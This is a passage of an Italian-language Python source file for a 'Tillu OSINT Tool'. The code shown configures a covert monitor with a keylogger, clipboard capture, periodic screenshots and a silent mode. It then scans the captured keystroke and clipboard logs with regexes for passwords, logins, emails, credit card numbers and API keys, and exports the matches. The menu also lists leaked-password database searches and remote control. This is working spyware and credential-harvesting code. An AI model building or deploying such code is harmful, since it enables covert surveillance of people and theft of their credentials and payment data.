            print(Colorate.Horizontal(Colors.cyan_to_blue, f"    • {key}: {value}"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  Opzioni:"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [1] Auto-avvio all'avvio del tool"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [2] Intervallo screenshot"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [3] Pattern sensibili"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [0] Salva e torna"))
        choice = input("\n  Scelta → ").strip()
        if choice == "1":
            auto_start = input("  Auto-avvio monitor all'avvio? (s/n) [n] → ").strip().lower()
            current_config['auto_start'] = auto_start == 's'
        elif choice == "2":
            interval = input("  Intervallo screenshot (secondi) [30] → ").strip()
            if interval.isdigit():
                current_config['screenshot_interval'] = int(interval)
        elif choice == "3":
            await self._edit_sensitive_patterns()
            return
        try:
            config_file.write_text(json.dumps(current_config, indent=2))
            self.display.success("✅ Configurazione salvata")
        except Exception as e:
            self.display.error(f"❌ Errore salvataggio: {e}")
    
    async def _edit_sensitive_patterns(self):
        patterns_file = self.system_monitor.base_dir / "sensitive_patterns.txt"
        if not patterns_file.exists():
            default_patterns = [
                "# Pattern per rilevamento dati sensibili",
                "# Un pattern per riga",
                "",
                "# Email",
                r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
                "",
                "# Password/Login",
                r'password[:\s]*([^\s]+)',
                r'login[:\s]*([^\s]+)',
                r'user(name)?[:\s]*([^\s]+)',
                "",
                "# Carte di credito",
                r'\b(?:\d{4}[-\s]?){3}\d{4}\b',
                r'card\s*#?\s*(\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4})',
                "",
                "# Token/API Key",
                r'[A-Za-z0-9]{20,}',
                r'(?:api[_-]?key|secret)[:\s]*([A-Za-z0-9]{20,})',
            ]
            patterns_file.write_text("\n".join(default_patterns))
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n🔍 EDIT PATTERN SENSIBILI"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "═" * 60))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  Pattern attuali:"))
        try:
            patterns = patterns_file.read_text().splitlines()
            for i, pattern in enumerate(patterns, 1):
                if pattern and not pattern.startswith("#"):
                    print(Colorate.Horizontal(Colors.cyan_to_blue, f"    {i:2d}. {pattern[:60]}"))
        except:
            pass
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  [1] Aggiungi pattern"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [2] Modifica pattern"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [3] Reset a default"))
        choice = input("\n  Scelta → ").strip()
        if choice == "1":
            new_pattern = input("\n  Nuovo pattern (regex) → ").strip()
            if new_pattern:
                try:
                    re.compile(new_pattern)
                    with open(patterns_file, 'a', encoding='utf-8') as f:
                        f.write(f"\n{new_pattern}")
                    self.display.success("✅ Pattern aggiunto")
                except re.error as e:
                    self.display.error(f"❌ Pattern non valido: {e}")
        elif choice == "3":
            confirm = input("\n  Reset a default? (s/n) → ").strip().lower()
            if confirm == 's':
                patterns_file.unlink()
                self.display.success("✅ Pattern resettati")
    
    async def _configure_custom_monitoring(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n🎛️  MONITOR PERSONALIZZATO"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "═" * 60))
        config = {}
        screenshots = input("  Attivare screenshot? (s/n) [s] → ").strip().lower()
        config['screenshots'] = screenshots != 'n'
        if config['screenshots']:
            interval = input("  Intervallo (secondi) [30] → ").strip()
            config['screenshot_interval'] = int(interval) if interval.isdigit() else 30
        keylogger = input("  Attivare keylogger? (s/n) [s] → ").strip().lower()
        config['keylogger'] = keylogger != 'n'
        clipboard = input("  Monitorare clipboard? (s/n) [s] → ").strip().lower()
        config['clipboard'] = clipboard != 'n'
        system_info = input("  Raccogliere system info? (s/n) [s] → ").strip().lower()
        config['system_info'] = system_info != 'n'
        silent = input("  Modalità silenziosa? (s/n) [s] → ").strip().lower()
        config['silent_mode'] = silent != 'n'
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  Configurazione:"))
        for key, value in config.items():
            print(Colorate.Horizontal(Colors.cyan_to_blue, f"    • {key}: {value}"))
        confirm = input("\n  Avviare con questa configurazione? (s/n) → ").strip().lower()
        if confirm == 's':
            success = self.system_monitor.start_all_monitors(
                silent_mode=config.get('silent_mode', True),
                screenshot=config.get('screenshots', True),
                screenshot_interval=config.get('screenshot_interval', 30)
            )
            if success:
                self.display.success("✅ Monitoraggio personalizzato avviato")
            else:
                self.display.error("❌ Errore nell'avvio")
    
    async def _clean_monitor_data(self):
        self.display.header()
        print(Colorate.Color(Colors.red, "\n⚠️  PULIZIA DATI MONITOR ⚠️"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\nQuesta operazione:"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  • Eliminerà TUTTI i dati raccolti"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  • Non può essere annullata"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  • Preserverà i file di configurazione"))
        confirm = input("\n  Sei sicuro? (scrivi 'CONFIRM') → ").strip()
        if confirm == 'CONFIRM':
            try:
                if self.system_monitor.active:
                    self.system_monitor.stop_all_monitors()
                import shutil
                if self.system_monitor.base_dir.exists():
                    shutil.rmtree(self.system_monitor.base_dir)
                    self.display.success("✅ Dati eliminati completamente")
                    self.system_monitor = SystemMonitor(self.config)
                else:
                    self.display.warning("⚠️  Nessun dato da eliminare")
            except Exception as e:
                self.display.error(f"❌ Errore nella pulizia: {e}")
    
    async def _search_sensitive_data(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n🔍 RICERCA DATI SENSIBILI"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "═" * 60))
        search_patterns = {
            'EMAIL': r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
            'PHONE': r'\b(?:\+?\d{1,3}[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}\b',
            'CREDIT_CARD': r'\b(?:\d{4}[-\s]?){3}\d{4}\b',
            'IP': r'\b(?:\d{1,3}\.){3}\d{1,3}\b',
            'URL': r'https?://[^\s]+',
            'PASSWORD': r'password[:\s]*([^\s]{6,})',
        }
        results = {}
        total_found = 0
        keystrokes_dir = self.system_monitor.directories['keystrokes']
        if keystrokes_dir.exists():
            self.display.info("🔎 Scansione keystrokes...")
            for file in keystrokes_dir.glob("*.log"):
                try:
                    with open(file, 'r', encoding='utf-8', errors='ignore') as f:
                        content = f.read()
                    file_results = {}
                    for label, pattern in search_patterns.items():
                        matches = re.findall(pattern, content, re.IGNORECASE)
                        if matches:
                            file_results[label] = matches
                            total_found += len(matches)
                    if file_results:
                        results[str(file.name)] = file_results
                except Exception as e:
                    logger.debug(f"Search error in {file}: {e}")
        clipboard_dir = self.system_monitor.directories['clipboard']
        if clipboard_dir.exists():
            self.display.info("🔎 Scansione clipboard...")
            for file in clipboard_dir.glob("*.log"):
                try:
                    with open(file, 'r', encoding='utf-8') as f:
                        for line in f:
                            try:
                                entry = json.loads(line.strip())
                                content = entry.get('preview', '')
                                for label, pattern in search_patterns.items():
                                    matches = re.findall(pattern, content, re.IGNORECASE)
                                    if matches:
                                        if file.name not in results:
                                            results[file.name] = {}
                                        if label not in results[file.name]:
                                            results[file.name][label] = []
                                        results[file.name][label].extend(matches)
                                        total_found += len(matches)
                            except:
                                pass
                except Exception as e:
                    logger.debug(f"Search error in {file}: {e}")
        if results:
            self.display.success(f"✅ Trovati {total_found} elementi sensibili")
            print(Colorate.Horizontal(Colors.cyan_to_blue, "\n📋 RISULTATI:"))
            for filename, file_results in results.items():
                print(Colorate.Horizontal(Colors.cyan_to_blue, f"\n  📄 {filename}:"))
                for label, matches in file_results.items():
                    unique_matches = list(set(matches))[:5]
                    print(Colorate.Horizontal(Colors.cyan_to_blue, f"    • {label}: {len(matches)} trovati"))
                    for match in unique_matches:
                        if len(str(match)) < 50:
                            print(Colorate.Horizontal(Colors.cyan_to_blue, f"      - {match}"))
                    if len(matches) > 5:
                        print(Colorate.Horizontal(Colors.cyan_to_blue, f"      ... e altri {len(matches)-5}"))
        else:
            self.display.warning("⚠️  Nessun dato sensibile trovato")
        if results:
            export = input("\n  Esportare risultati? (s/n) → ").strip().lower()
            if export == 's':
                export_file = Path("sensitive_data_export.json")
                try:
                    with open(export_file, 'w', encoding='utf-8') as f:
                        json.dump(results, f, indent=2, ensure_ascii=False)
                    self.display.success(f"✅ Risultati esportati in {export_file}")
                except Exception as e:
                    self.display.error(f"❌ Errore esportazione: {e}")
    
    # ---------- Main menu and run loop ----------
    def show_menu(self):
        self.display.header()
        print(Colorate.Horizontal(Colors.cyan_to_blue, "\n══════════════════════════════════════════════════════════════════════════════"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "                                 TILLU OSINT TOOL                                 "))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "══════════════════════════════════════════════════════════════════════════════\n"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [1] 🔍 Ricerca Telefono (Standard)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [2] 📧 Trova Email da Telefono (POTENZIATO) ⭐"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [3] 🌐 Ricerca IP"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [4] 📧 Ricerca Email Breach"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [5] 👤 Username OSINT - 40+ Piattaforme"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [6] 🌐 Domain OSINT - Analisi Completa"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [7] 🔒 Database Privati (Password/Leak)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [8] 📁 Importa Dati Leak"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [9] 📊 Statistiche Database"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [A] 🔑 Gestisci API Keys"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [M] 🕵️  Sistema Monitor (Avanzato)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [S] 📊 Statistiche Monitor"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [C] 🔍 Cerca Dati Sensibili"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [G] 🌐 Geolocalizzazione IP (Coordinate+Mappa)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [R] 🖥️  Controllo Remoto (Con Consenso)"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  [0] ❌ Esci\n"))
        monitor_status = "🟢 ATTIVO" if self.system_monitor.active else "🔴 FERMO"
        print(Colorate.Horizontal(Colors.cyan_to_blue, f"  Status Monitor: {monitor_status}"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "══════════════════════════════════════════════════════════════════════════════\n"))
    
    async def run(self):
        logger.info("Tillu OSINT Tool avviato con sistema di monitoraggio")
        while self.running:
            self.show_menu()
            choice = input("  Scegli opzione → ").strip().lower()
            try:
                if choice == '1':
                    await self.phone_search()
                elif choice == '2':
                    await self.email_from_phone_search()
                elif choice == '3':
                    await self.ip_search()
                elif choice == '4':
                    await self.email_search()
                elif choice == '5':
                    await self.username_osint_search()
                elif choice == '6':
                    await self.domain_osint_search()
                elif choice == '7':
                    await self.private_database_search()
                elif choice == '8':
                    await self.import_leak_data()
                elif choice == '9':
                    self.database_stats()
                elif choice == 'a':
                    self.change_api_key()
                elif choice == 'm':
                    await self.start_advanced_monitoring()
                elif choice == 's':
                    await self._show_monitor_stats()
                    input("\n  Premi Enter per continuare...")
                elif choice == 'c':
                    await self._search_sensitive_data()
                    input("\n  Premi Enter per continuare...")
                elif choice == 'g':
                    await self.geolocate_ip_menu()
                elif choice == 'r':
                    await self.remote_control_menu()
                elif choice == '0':
                    self.running = False
                    if self.system_monitor.active:
                        self.system_monitor.stop_all_monitors()
                    logger.info("Tool chiuso dall'utente")
                    self.display.success("Arrivederci! 👋")
                    await asyncio.sleep(1)
                else:
                    self.display.error("Opzione non valida")
                    await asyncio.sleep(1)
            except KeyboardInterrupt:
                logger.info("Interruzione da tastiera")
                self.running = False
                if self.system_monitor.active:
                    self.system_monitor.stop_all_monitors()
            except Exception as e:
                logger.error(f"Errore inaspettato: {e}", exc_info=True)
                self.display.error(f"Errore: {str(e)}")
                await asyncio.sleep(2)

# ============================================================================
# MAIN ENTRY POINT
# ============================================================================
if __name__ == "__main__":
    if os.name == "nt":
        System.Title("Tillu OSINT Tool - Enhanced v2.0")
        if os.getenv("TILLU_RESIZE_TERMINAL", "0").strip().lower() in {"1", "true", "yes", "on"}:
            System.Size(160, 48)

    # Check for required packages
    required_packages = ['mss', 'pyautogui', 'pynput', 'psutil']
    missing_packages = []
    for package in required_packages:
        try:
            __import__(package)
        except ImportError:
            missing_packages.append(package)
    if missing_packages:
        print(Colorate.Color(Colors.yellow, f"\n⚠️  Pacchetti mancanti: {', '.join(missing_packages)}"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, "  Installa con:"))
        print(Colorate.Horizontal(Colors.cyan_to_blue, f"  python -m pip install {' '.join(missing_packages)}"))
        install = input("\n  Installare ora? (s/n): ").strip().lower()
        if install == 's':
            import subprocess
            try:
                subprocess.check_call(['python', '-m', 'pip', 'install'] + missing_packages)
                print(Colorate.Color(Colors.green, "\n✅ Pacchetti installati con successo!"))
                time.sleep(2)
            except:
                print(Colorate.Color(Colors.red, "\n❌ Errore durante l'installazione"))
                print(Colorate.Horizontal(Colors.cyan_to_blue, "\n  Installa manualmente i pacchetti mancanti"))
                time.sleep(3)

    # Avvia tool
    tool = OSINTTool()
    try:
        asyncio.run(tool.run())
    except KeyboardInterrupt:
        print("\n\n  Tool interrotto. Arrivederci! 👋")
    except Exception as e:
        logger.error(f"Errore fatale: {e}", exc_info=True)
        print(f"\n  ❌ Errore fatale: {e}")
